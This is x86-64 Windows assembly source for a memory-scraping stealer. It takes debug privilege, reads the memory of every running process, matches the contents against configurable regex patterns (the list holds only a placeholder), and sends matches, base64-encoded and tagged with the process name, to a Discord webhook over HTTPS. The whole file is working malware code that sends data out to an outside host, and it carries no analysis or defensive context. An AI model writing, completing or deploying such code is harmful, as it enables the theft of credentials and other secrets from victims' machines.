default rel
bits 64

extern CreateToolhelp32Snapshot
extern Process32FirstW
extern Process32NextW
extern CloseHandle
extern OpenProcess
extern VirtualQueryEx
extern ReadProcessMemory
extern GetCurrentProcess
extern GetCurrentProcessId
extern OpenProcessToken
extern LookupPrivilegeValueW
extern AdjustTokenPrivileges
extern ExitProcess

extern WinHttpOpen
extern WinHttpConnect
extern WinHttpOpenRequest
extern WinHttpSendRequest
extern WinHttpReceiveResponse
extern WinHttpCloseHandle

global start

%define INBUF_SZ   1048576
%define OVL        4095
%define CHUNK_RAW  1494
%define MAXTOK     2048
%define MAXCLS     64
%define MAXPAT     128
%define INF        0xFFFF

section .data
sedebug:    dw __utf16__('SeDebugPrivilege'), 0
b64tab:     db "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"

cls_d:      db 0,0,0,0,0,0,0xFF,0x03
            db 0,0,0,0,0,0,0,0
            db 0,0,0,0,0,0,0,0
            db 0,0,0,0,0,0,0,0
cls_w:      db 0,0,0,0,0,0,0xFF,0x03
            db 0xFE,0xFF,0xFF,0x87,0xFE,0xFF,0xFF,0x07
            db 0,0,0,0,0,0,0,0
            db 0,0,0,0,0,0,0,0
cls_s:      db 0,0x3E,0,0,0x01,0,0,0
            db 0,0,0,0,0,0,0,0
            db 0,0,0,0,0,0,0,0
            db 0,0,0,0,0,0,0,0

wua:        dw __utf16__('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'), 0
disc_host:  dw __utf16__('discord.com'), 0
disc_verb:  dw __utf16__('POST'), 0
disc_path:  dw __utf16__('/api/webhooks/x/y'), 0
ct_hdr:     dw __utf16__('Content-Type: application/json'), 0

json_pre:   db '{"content":"'
json_suf:   db '"}'

patterns:
    db "target (accepts patterns)", 0
    db 0

section .bss align=16
alignb 16
mbi:        resb 48
alignb 16
pe:         resb 568
alignb 16
tp:         resb 16
alignb 16
toks:       resb MAXTOK*8
alignb 16
clsbm:      resb MAXCLS*32
alignb 16
pfb:        resb MAXPAT*32
alignb 16
rawbuf:     resb 8192
alignb 16
msgbuf:     resb 2048
alignb 16
namebuf:    resb 64
alignb 8
htoken:     resq 1
nread:      resq 1
want:       resq 1
chunk_base: resq 1
chunk_n:    resq 1
acc:        resq 1
npat:       resq 1
ntok:       resq 1
ncls:       resq 1
pat_first:  resq MAXPAT
pat_n:      resq MAXPAT
pat_next:   resq MAXPAT
cur_k:      resq 1
cur_first:  resq 1
cur_end:    resq 1
cur_limit:  resq 1
cur_pfb:    resq 1
i_pos:      resq 1
emit_off:   resq 1
emit_len:   resq 1
alt_start:  resq 1
pc_bm:      resq 1
pc_idx:     resq 1
pc_lo:      resd 1
pc_hi:      resd 1
pc_neg:     resb 1
hdr_done:   resb 1
seen_n:     resq 1
selfpid:    resd 1
rawlen:     resq 1
er_len:     resq 1
sm_src:     resq 1
sm_n:       resq 1
body_ptr:   resq 1
body_len:   resq 1
hsession:   resq 1
hconnect:   resq 1
hreq:       resq 1
alignb 16
seen:       resq 1048576
alignb 16
inbuf:      resb INBUF_SZ

section .text
start:
    sub     rsp, 72

    lea     rcx, [wua]
    xor     edx, edx
    xor     r8d, r8d
    xor     r9d, r9d
    mov     qword [rsp + 32], 0
    call    WinHttpOpen
    test    rax, rax
    jz      .finish_fail
    mov     [hsession], rax

    mov     rcx, rax
    lea     rdx, [disc_host]
    mov     r8d, 443
    xor     r9d, r9d
    call    WinHttpConnect
    test    rax, rax
    jz      .finish_fail
    mov     [hconnect], rax

    call    compile

    call    GetCurrentProcessId
    mov     [selfpid], eax

    call    GetCurrentProcess
    mov     rcx, rax
    mov     edx, 0x28
    lea     r8, [htoken]
    call    OpenProcessToken
    test    eax, eax
    jz      .nopriv
    xor     ecx, ecx
    lea     rdx, [sedebug]
    lea     r8, [tp + 4]
    call    LookupPrivilegeValueW
    test    eax, eax
    jz      .nopriv
    mov     dword [tp], 1
    mov     dword [tp + 12], 2
    mov     rcx, [htoken]
    xor     edx, edx
    lea     r8, [tp]
    xor     r9d, r9d
    mov     qword [rsp + 32], 0
    mov     qword [rsp + 40], 0
    call    AdjustTokenPrivileges
.nopriv:

    mov     ecx, 2
    xor     edx, edx
    call    CreateToolhelp32Snapshot
    cmp     rax, -1
    je      .finish
    mov     r14, rax
    mov     dword [pe], 568
    mov     rcx, r14
    lea     rdx, [pe]
    call    Process32FirstW
.ploop:
    test    eax, eax
    jz      .finish
    mov     eax, [pe + 8]
    cmp     eax, [selfpid]
    je      .next
    test    eax, eax
    jz      .next

    mov     ecx, 0x0410
    xor     edx, edx
    mov     r8d, [pe + 8]
    call    OpenProcess
    test    rax, rax
    jz      .next
    mov     r13, rax

    mov     byte [hdr_done], 0
    call    reset_next
    xor     ebx, ebx

.walk:
    mov     rcx, r13
    mov     rdx, rbx
    lea     r8, [mbi]
    mov     r9d, 48
    call    VirtualQueryEx
    test    rax, rax
    jz      .closeproc
    call    readable
    test    eax, eax
    jz      .skipreg

    mov     rbx, [mbi]
    mov     r15, rbx
    add     r15, [mbi + 24]

.dump:
    cmp     rbx, r15
    jae     .regdone
    mov     rax, r15
    sub     rax, rbx
    mov     edx, INBUF_SZ
    cmp     rax, rdx
    cmova   rax, rdx
    mov     [want], rax

    mov     qword [nread], 0
    mov     rcx, r13
    mov     rdx, rbx
    lea     r8, [inbuf]
    mov     r9, rax
    lea     rax, [nread]
    mov     [rsp + 32], rax
    call    ReadProcessMemory
    mov     rcx, [nread]
    test    rcx, rcx
    jz      .skipchunk

    mov     [chunk_n], rcx
    mov     [chunk_base], rbx
    mov     rdx, rcx
    lea     r8, [rbx + rcx]
    cmp     r8, r15
    jae     .have
    cmp     rcx, OVL
    jbe     .have
    sub     rdx, OVL
.have:
    mov     [acc], rdx
    call    scan_all
    add     rbx, [acc]
    jmp     .dump

.skipchunk:
    add     rbx, [want]
    jmp     .dump

.regdone:
.skipreg:
    mov     rbx, [mbi]
    add     rbx, [mbi + 24]
    jc      .closeproc
    jmp     .walk

.closeproc:
    mov     rcx, r13
    call    CloseHandle

.next:
    mov     rcx, r14
    lea     rdx, [pe]
    call    Process32NextW
    jmp     .ploop

.finish:
    call    final_flush
    mov     rcx, [hconnect]
    call    WinHttpCloseHandle
    mov     rcx, [hsession]
    call    WinHttpCloseHandle
    xor     ecx, ecx
    call    ExitProcess

.finish_fail:
    mov     ecx, 1
    call    ExitProcess

readable:
    xor     eax, eax
    cmp     dword [mbi + 32], 0x1000
    jne     .r
    mov     ecx, [mbi + 36]
    test    ecx, ecx
    jz      .r
    test    ecx, 0x101
    jnz     .r
    mov     eax, 1
.r:
    ret

hexdig:
    cmp     al, '9'
    jbe     .hd09
    or      al, 0x20
    sub     al, 'a' - 10
    movzx   eax, al
    ret
.hd09:
    sub     al, '0'
    movzx   eax, al
    ret

escape_char:
    movzx   eax, byte [rsi]
    cmp     eax, 'x'
    je      .ec_hex
    cmp     eax, 'n'
    je      .ec_n
    cmp     eax, 'r'
    je      .ec_r
    cmp     eax, 't'
    je      .ec_t
    test    eax, eax
    jz      .ec_ret
    inc     rsi
.ec_ret:
    ret
.ec_n:
    mov     eax, 10
    inc     rsi
    ret
.ec_r:
    mov     eax, 13
    inc     rsi
    ret
.ec_t:
    mov     eax, 9
    inc     rsi
    ret
.ec_hex:
    inc     rsi
    movzx   eax, byte [rsi]
    call    hexdig
    mov     r8d, eax
    shl     r8d, 4
    movzx   eax, byte [rsi + 1]
    call    hexdig
    or      eax, r8d
    add     rsi, 2
    ret

parse_num:
    xor     eax, eax
.pn:
    movzx   r10d, byte [rsi]
    sub     r10d, '0'
    cmp     r10d, 9
    ja      .pnd
    imul    eax, eax, 10
    add     eax, r10d
    inc     rsi
    jmp     .pn
.pnd:
    ret

new_class:
    mov     rdx, [ncls]
    cmp     rdx, MAXCLS
    jb      .nc_ok
    xor     edx, edx
.nc_ok:
    mov     rdi, rdx
    shl     rdi, 5
    lea     rax, [clsbm]
    add     rdi, rax
    mov     r11, rdi
    xor     eax, eax
    mov     ecx, 32
    rep stosb
    mov     rdi, r11
    cmp     qword [ncls], MAXCLS
    jae     .nc_ret
    inc     qword [ncls]
.nc_ret:
    ret

push_tok:
    mov     rcx, [ntok]
    cmp     rcx, MAXTOK
    jae     .pt_full
    mov     r10, rcx
    shl     r10, 3
    lea     rdi, [toks]
    add     rdi, r10
    mov     [rdi], al
    mov     [rdi + 1], dl
    mov     word [rdi + 2], 1
    mov     word [rdi + 4], 1
    inc     qword [ntok]
.pt_full:
    ret

set_quant:
    mov     rax, [ntok]
    cmp     rax, [alt_start]
    jbe     .sq_none
    dec     rax
    shl     rax, 3
    lea     rdi, [toks]
    add     rdi, rax
    mov     [rdi + 2], cx
    mov     [rdi + 4], r8w
.sq_none:
    ret

lit_token:
    mov     r9d, eax
    test    r12d, r12d
    jz      .lt_plain
    mov     edx, eax
    or      edx, 0x20
    cmp     edx, 'a'
    jb      .lt_plain
    cmp     edx, 'z'
    ja      .lt_plain
    call    new_class
    mov     ecx, r9d
    or      ecx, 0x20
    bts     [rdi], rcx
    mov     ecx, r9d
    and     ecx, 0xDF
    bts     [rdi], rcx
    mov     eax, 2
    call    push_tok
    ret
.lt_plain:
    xor     eax, eax
    mov     edx, r9d
    call    push_tok
    ret

class_char:
    movzx   eax, byte [rsi]
    cmp     eax, '\'
    jne     .cc_plain
    inc     rsi
    jmp     escape_char
.cc_plain:
    inc     rsi
    ret

pc_shorthand:
    mov     r8d, eax
    or      eax, 0x20
    lea     r10, [cls_d]
    cmp     eax, 'd'
    je      .ps_go
    lea     r10, [cls_w]
    cmp     eax, 'w'
    je      .ps_go
    lea     r10, [cls_s]
.ps_go:
    xor     r11d, r11d
    test    r8d, 0x20
    jnz     .ps_or
    mov     r11d, 0xFF
.ps_or:
    mov     rdi, [pc_bm]
    xor     ecx, ecx
.ps_l:
    cmp     ecx, 32
    jae     .ps_end
    movzx   eax, byte [r10 + rcx]
    xor     eax, r11d
    or      byte [rdi + rcx], al
    inc     ecx
    jmp     .ps_l
.ps_end:
    add     rsi, 2
    ret

fold_bitmap:
    mov     ecx, 'A'
.fb:
    cmp     ecx, 'Z'
    ja      .fbd
    mov     edx, ecx
    add     edx, 32
    bt      [rdi], rcx
    jc      .fbs
    bt      [rdi], rdx
    jnc     .fbn
.fbs:
    bts     [rdi], rcx
    bts     [rdi], rdx
.fbn:
    inc     ecx
    jmp     .fb
.fbd:
    ret

parse_class:
    inc     rsi
    mov     byte [pc_neg], 0
    cmp     byte [rsi], '^'
    jne     .pc_init
    mov     byte [pc_neg], 1
    inc     rsi
.pc_init:
    call    new_class
    mov     [pc_bm], rdi
    mov     [pc_idx], rdx
.pc_loop:
    movzx   eax, byte [rsi]
    test    eax, eax
    jz      .pc_end
    cmp     eax, ']'
    je      .pc_close
    cmp     eax, '\'
    jne     .pc_single
    cmp     byte [rsi + 1], 0
    je      .pc_trail
    movzx   eax, byte [rsi + 1]
    mov     edx, eax
    or      edx, 0x20
    cmp     edx, 'd'
    je      .pc_sh
    cmp     edx, 'w'
    je      .pc_sh
    cmp     edx, 's'
    je      .pc_sh
    call    class_char
    jmp     .pc_range
.pc_sh:
    call    pc_shorthand
    jmp     .pc_loop
.pc_trail:
    inc     rsi
    jmp     .pc_end
.pc_single:
    call    class_char
.pc_range:
    mov     [pc_lo], eax
    cmp     byte [rsi], '-'
    jne     .pc_one
    cmp     byte [rsi + 1], ']'
    je      .pc_one
    cmp     byte [rsi + 1], 0
    je      .pc_one
    inc     rsi
    call    class_char
    mov     [pc_hi], eax
    jmp     .pc_bits
.pc_one:
    mov     [pc_hi], eax
.pc_bits:
    mov     ecx, [pc_lo]
.pc_bl:
    cmp     ecx, [pc_hi]
    jg      .pc_loop
    mov     rdi, [pc_bm]
    bts     [rdi], rcx
    inc     ecx
    jmp     .pc_bl
.pc_close:
    inc     rsi
.pc_end:
    mov     rdi, [pc_bm]
    cmp     r12d, 0
    je      .pc_nofold
    call    fold_bitmap
.pc_nofold:
    cmp     byte [pc_neg], 0
    je      .pc_done
    xor     ecx, ecx
.pc_inv:
    not     byte [rdi + rcx]
    inc     ecx
    cmp     ecx, 32
    jb      .pc_inv
.pc_done:
    mov     rdx, [pc_idx]
    ret

build_pfb:
    mov     rax, [npat]
    lea     rdx, [pat_first]
    mov     rcx, [rdx + rax*8]
    shl     rcx, 3
    lea     rdi, [toks]
    add     rdi, rcx
    lea     r8, [pfb]
    mov     r9, rax
    shl     r9, 5
    add     r8, r9
    cmp     word [rdi + 2], 0
    je      .bp_all
    movzx   eax, byte [rdi]
    cmp     eax, 1
    je      .bp_all
    cmp     eax, 2
    je      .bp_class
    xor     eax, eax
    call    fill32
    movzx   ecx, byte [rdi + 1]
    bts     [r8], rcx
    ret
.bp_class:
    movzx   eax, byte [rdi + 1]
    shl     eax, 5
    lea     r9, [clsbm]
    add     r9, rax
    xor     ecx, ecx
.bp_c:
    cmp     ecx, 32
    jae     .bp_cd
    movzx   eax, byte [r9 + rcx]
    mov     [r8 + rcx], al
    inc     ecx
    jmp     .bp_c
.bp_cd:
    ret
.bp_all:
    mov     al, 0xFF
    call    fill32
    ret

fill32:
    xor     ecx, ecx
.f3:
    cmp     ecx, 32
    jae     .f3d
    mov     [r8 + rcx], al
    inc     ecx
    jmp     .f3
.f3d:
    ret

compile:
    mov     qword [npat], 0
    mov     qword [ntok], 0
    mov     qword [ncls], 0
    lea     rsi, [patterns]
.rule:
    cmp     byte [rsi], 0
    je      .done
.alt:
    xor     r12d, r12d
    cmp     byte [rsi], '~'
    jne     .alt_go
    mov     r12d, 1
    inc     rsi
.alt_go:
    mov     rax, [npat]
    mov     rcx, [ntok]
    lea     rdx, [pat_first]
    mov     [rdx + rax*8], rcx
    mov     [alt_start], rcx
.tok:
    movzx   eax, byte [rsi]
    test    eax, eax
    jz      .altend
    cmp     eax, '|'
    je      .altend
    cmp     eax, '*'
    je      .qstar
    cmp     eax, '+'
    je      .qplus
    cmp     eax, '?'
    je      .qopt
    cmp     eax, '{'
    je      .qbrace
    cmp     eax, '.'
    je      .tany
    cmp     eax, '['
    je      .tclass
    cmp     eax, '\'
    je      .tesc
    inc     rsi
    call    lit_token
    jmp     .tok

.qstar:
    inc     rsi
    xor     ecx, ecx
    mov     r8d, INF
    call    set_quant
    jmp     .tok
.qplus:
    inc     rsi
    mov     ecx, 1
    mov     r8d, INF
    call    set_quant
    jmp     .tok
.qopt:
    inc     rsi
    xor     ecx, ecx
    mov     r8d, 1
    call    set_quant
    jmp     .tok
.qbrace:
    inc     rsi
    call    parse_num
    mov     ecx, eax
    mov     r8d, eax
    cmp     byte [rsi], ','
    jne     .qb_close
    inc     rsi
    mov     r8d, INF
    cmp     byte [rsi], '}'
    je      .qb_close
    call    parse_num
    mov     r8d, eax
.qb_close:
    cmp     byte [rsi], '}'
    jne     .qb_set
    inc     rsi
.qb_set:
    call    set_quant
    jmp     .tok

.tany:
    inc     rsi
    mov     eax, 1
    xor     edx, edx
    call    push_tok
    jmp     .tok

.tclass:
    call    parse_class
    mov     eax, 2
    call    push_tok
    jmp     .tok

.tesc:
    cmp     byte [rsi + 1], 0
    jne     .tesc_ok
    inc     rsi
    jmp     .altend
.tesc_ok:
    movzx   eax, byte [rsi + 1]
    mov     edx, eax
    or      edx, 0x20
    cmp     edx, 'd'
    je      .tesc_sh
    cmp     edx, 'w'
    je      .tesc_sh
    cmp     edx, 's'
    je      .tesc_sh
    inc     rsi
    call    escape_char
    call    lit_token
    jmp     .tok
.tesc_sh:
    mov     r9d, eax
    call    new_class
    mov     [pc_bm], rdi
    mov     [pc_idx], rdx
    mov     eax, r9d
    call    pc_shorthand
    mov     rdx, [pc_idx]
    mov     eax, 2
    call    push_tok
    jmp     .tok

.altend:
    mov     rax, [npat]
    cmp     rax, MAXPAT
    jae     .ae_skip
    lea     rdx, [pat_first]
    mov     rcx, [rdx + rax*8]
    mov     r8, [ntok]
    sub     r8, rcx
    lea     rdx, [pat_n]
    mov     [rdx + rax*8], r8
    test    r8, r8
    jz      .ae_skip
    call    build_pfb
    inc     qword [npat]
.ae_skip:
    movzx   eax, byte [rsi]
    cmp     eax, '|'
    jne     .rulend
    inc     rsi
    jmp     .alt
.rulend:
    inc     rsi
    jmp     .rule
.done:
    ret

reset_next:
    mov     rcx, [npat]
    lea     rdx, [pat_next]
.rn:
    test    rcx, rcx
    jz      .rd
    dec     rcx
    mov     qword [rdx + rcx*8], 0
    jmp     .rn
.rd:
    ret

testtok:
    mov     eax, edx
    shl     rax, 3
    lea     rcx, [toks]
    add     rcx, rax
    movzx   eax, byte [rcx]
    movzx   r8d, byte [rcx + 1]
    lea     r10, [inbuf]
    movzx   r9d, byte [r10 + rsi]
    cmp     eax, 0
    je      .tlit
    cmp     eax, 1
    je      .ttrue
    mov     eax, r8d
    shl     eax, 5
    lea     r11, [clsbm]
    add     r11, rax
    mov     eax, r9d
    shr     eax, 3
    movzx   eax, byte [r11 + rax]
    and     r9d, 7
    bt      eax, r9d
    jc      .ttrue
    xor     eax, eax
    ret
.tlit:
    cmp     r9d, r8d
    je      .ttrue
    xor     eax, eax
    ret
.ttrue:
    mov     eax, 1
    ret

m:
    push    rbx
    push    rbp
    push    r12
    push    r13
    push    r14
    push    r15
    mov     ebx, edx
    mov     rbp, rsi
    cmp     rbx, [cur_end]
    jne     .mk
    mov     rax, rbp
    jmp     .mret
.mk:
    mov     rax, rbx
    shl     rax, 3
    lea     r14, [toks]
    add     r14, rax
    xor     r12d, r12d
.mc:
    movzx   eax, word [r14 + 4]
    cmp     eax, 0xFFFF
    jne     .mlim
    mov     eax, 0x7fffffff
.mlim:
    cmp     r12, rax
    jae     .mcd
    lea     rax, [rbp + r12]
    cmp     rax, [cur_limit]
    jae     .mcd
    mov     rsi, rax
    mov     edx, ebx
    call    testtok
    test    eax, eax
    jz      .mcd
    inc     r12
    jmp     .mc
.mcd:
    movzx   r15d, word [r14 + 2]
    mov     r13, r12
.mn:
    cmp     r13, r15
    jl      .mfail
    lea     rsi, [rbp + r13]
    lea     edx, [rbx + 1]
    call    m
    cmp     rax, -1
    jne     .mret
    dec     r13
    jmp     .mn
.mfail:
    mov     rax, -1
.mret:
    pop     r15
    pop     r14
    pop     r13
    pop     r12
    pop     rbp
    pop     rbx
    ret

scan_all:
    sub     rsp, 8
    mov     qword [cur_k], 0
.sa:
    mov     rax, [cur_k]
    cmp     rax, [npat]
    jae     .sa_done
    call    scanp
    inc     qword [cur_k]
    jmp     .sa
.sa_done:
    add     rsp, 8
    ret

scanp:
    sub     rsp, 8
    mov     rax, [cur_k]
    lea     rcx, [pat_n]
    cmp     qword [rcx + rax*8], 0
    je      .pdone
    lea     rcx, [pat_first]
    mov     rdx, [rcx + rax*8]
    mov     [cur_first], rdx
    lea     rcx, [pat_n]
    add     rdx, [rcx + rax*8]
    mov     [cur_end], rdx
    lea     rcx, [pat_next]
    mov     rdx, [rcx + rax*8]
    sub     rdx, [chunk_base]
    jg      .st_ok
    xor     edx, edx
.st_ok:
    mov     [i_pos], rdx
    mov     rax, [cur_k]
    shl     rax, 5
    lea     r8, [pfb]
    add     r8, rax
    mov     [cur_pfb], r8
.sloop:
    mov     rsi, [i_pos]
    cmp     rsi, [acc]
    jae     .pdone
    lea     rcx, [inbuf]
    movzx   eax, byte [rcx + rsi]
    mov     r8, [cur_pfb]
    mov     edx, eax
    shr     edx, 3
    movzx   edx, byte [r8 + rdx]
    and     eax, 7
    bt      edx, eax
    jnc     .snext
    lea     rdx, [rsi + OVL]
    mov     rcx, [chunk_n]
    cmp     rdx, rcx
    jbe     .lok
    mov     rdx, rcx
.lok:
    mov     [cur_limit], rdx
    mov     rdx, [cur_first]
    call    m
    cmp     rax, -1
    je      .snext
    mov     rsi, [i_pos]
    mov     r8, rax
    sub     r8, rsi
    jz      .snext
    mov     [emit_len], r8
    mov     [emit_off], rsi
    mov     rdx, [chunk_base]
    add     rdx, rsi
    add     rdx, r8
    mov     rax, [cur_k]
    lea     rcx, [pat_next]
    mov     [rcx + rax*8], rdx
    lea     rsi, [inbuf]
    add     rsi, [emit_off]
    mov     rcx, [emit_len]
    call    dedupe
    test    eax, eax
    jz      .adv
    call    emit
.adv:
    mov     rax, [emit_off]
    add     rax, [emit_len]
    mov     [i_pos], rax
    jmp     .sloop
.snext:
    inc     qword [i_pos]
    jmp     .sloop
.pdone:
    add     rsp, 8
    ret

dedupe:
    mov     rdx, 0xcbf29ce484222325
    mov     r8, 0x100000001b3
.dh:
    test    rcx, rcx
    jz      .dhd
    movzx   eax, byte [rsi]
    xor     rdx, rax
    imul    rdx, r8
    inc     rsi
    dec     rcx
    jmp     .dh
.dhd:
    or      rdx, 1
    cmp     qword [seen_n], 900000
    jae     .dnew
    mov     r9, rdx
    mov     r10, rdx
    and     r10, 0xFFFFF
    lea     r11, [seen]
.dp:
    mov     rax, [r11 + r10*8]
    test    rax, rax
    jz      .dins
    cmp     rax, r9
    je      .dold
    inc     r10
    and     r10, 0xFFFFF
    jmp     .dp
.dins:
    mov     [r11 + r10*8], r9
    inc     qword [seen_n]
.dnew:
    mov     eax, 1
    ret
.dold:
    xor     eax, eax
    ret

emit:
    cmp     byte [hdr_done], 0
    jne     .e1
    mov     byte [hdr_done], 1
    call    write_header
.e1:
    lea     rsi, [inbuf]
    add     rsi, [emit_off]
    mov     rcx, [emit_len]
    mov     rdx, [chunk_base]
    add     rdx, [emit_off]
    jmp     emit_rec

write_header:
    lea     rsi, [pe + 44]
    xor     ecx, ecx
    lea     rdi, [namebuf]
.wn:
    cmp     ecx, 64
    jae     .wd
    movzx   eax, word [rsi]
    test    eax, eax
    jz      .wd
    mov     [rdi + rcx], al
    add     rsi, 2
    inc     ecx
    jmp     .wn
.wd:
    lea     rsi, [namebuf]
    xor     edx, edx
    call    emit_rec
    ret

emit_rec:
    mov     [er_len], rcx
    lea     rdi, [rawbuf]
    add     rdi, [rawlen]
    mov     [rdi], rdx
    mov     [rdi + 8], cx
    add     rdi, 10
    rep movsb
    mov     rax, [er_len]
    add     rax, 10
    add     [rawlen], rax
    jmp     drain

drain:
    cmp     qword [rawlen], CHUNK_RAW
    jb      .dd
    lea     rsi, [rawbuf]
    mov     rcx, CHUNK_RAW
    call    send_msg
    lea     rsi, [rawbuf + CHUNK_RAW]
    lea     rdi, [rawbuf]
    mov     rcx, [rawlen]
    sub     rcx, CHUNK_RAW
    mov     rax, rcx
    rep movsb
    mov     [rawlen], rax
    jmp     drain
.dd:
    ret

final_flush:
    cmp     qword [rawlen], 0
    je      .ff
    lea     rsi, [rawbuf]
    mov     rcx, [rawlen]
    call    send_msg
    mov     qword [rawlen], 0
.ff:
    ret

send_msg:
    mov     [sm_src], rsi
    mov     [sm_n], rcx
    lea     rdi, [msgbuf]
    lea     rsi, [json_pre]
    mov     ecx, 12
    rep movsb
    mov     rsi, [sm_src]
    mov     rcx, [sm_n]
    call    b64enc
    lea     rsi, [json_suf]
    mov     ecx, 2
    rep movsb
    lea     rax, [msgbuf]
    mov     rdx, rdi
    sub     rdx, rax
    mov     [body_ptr], rax
    mov     [body_len], rdx
    call    post_body
    ret

b64enc:
    lea     r10, [b64tab]
.b3:
    cmp     rcx, 3
    jb      .btail
    movzx   eax, byte [rsi]
    shl     eax, 16
    movzx   edx, byte [rsi + 1]
    shl     edx, 8
    or      eax, edx
    movzx   edx, byte [rsi + 2]
    or      eax, edx
    mov     edx, eax
    shr     edx, 18
    movzx   r8d, byte [r10 + rdx]
    mov     [rdi], r8b
    mov     edx, eax
    shr     edx, 12
    and     edx, 63
    movzx   r8d, byte [r10 + rdx]
    mov     [rdi + 1], r8b
    mov     edx, eax
    shr     edx, 6
    and     edx, 63
    movzx   r8d, byte [r10 + rdx]
    mov     [rdi + 2], r8b
    and     eax, 63
    movzx   r8d, byte [r10 + rax]
    mov     [rdi + 3], r8b
    add     rsi, 3
    add     rdi, 4
    sub     rcx, 3
    jmp     .b3
.btail:
    test    rcx, rcx
    jz      .bdone
    movzx   eax, byte [rsi]
    shl     eax, 16
    cmp     rcx, 2
    jb      .b1
    movzx   edx, byte [rsi + 1]
    shl     edx, 8
    or      eax, edx
.b1:
    mov     edx, eax
    shr     edx, 18
    movzx   r8d, byte [r10 + rdx]
    mov     [rdi], r8b
    mov     edx, eax
    shr     edx, 12
    and     edx, 63
    movzx   r8d, byte [r10 + rdx]
    mov     [rdi + 1], r8b
    mov     byte [rdi + 2], '='
    cmp     rcx, 2
    jb      .b2
    mov     edx, eax
    shr     edx, 6
    and     edx, 63
    movzx   r8d, byte [r10 + rdx]
    mov     [rdi + 2], r8b
.b2:
    mov     byte [rdi + 3], '='
    add     rdi, 4
.bdone:
    ret

post_body:
    push    rbp
    mov     rbp, rsp
    and     rsp, -16
    sub     rsp, 96

    mov     rcx, [hconnect]
    lea     rdx, [disc_verb]
    lea     r8, [disc_path]
    xor     r9d, r9d
    mov     qword [rsp + 32], 0
    mov     qword [rsp + 40], 0
    mov     qword [rsp + 48], 0x00800000
    call    WinHttpOpenRequest
    test    rax, rax
    jz      .pdone
    mov     [hreq], rax

    mov     rcx, rax
    lea     rdx, [ct_hdr]
    mov     r8d, -1
    mov     r9, [body_ptr]
    mov     rax, [body_len]
    mov     [rsp + 32], rax
    mov     [rsp + 40], rax
    mov     qword [rsp + 48], 0
    call    WinHttpSendRequest

    mov     rcx, [hreq]
    xor     edx, edx
    call    WinHttpReceiveResponse

    mov     rcx, [hreq]
    call    WinHttpCloseHandle
.pdone:
    mov     rsp, rbp
    pop     rbp
    ret
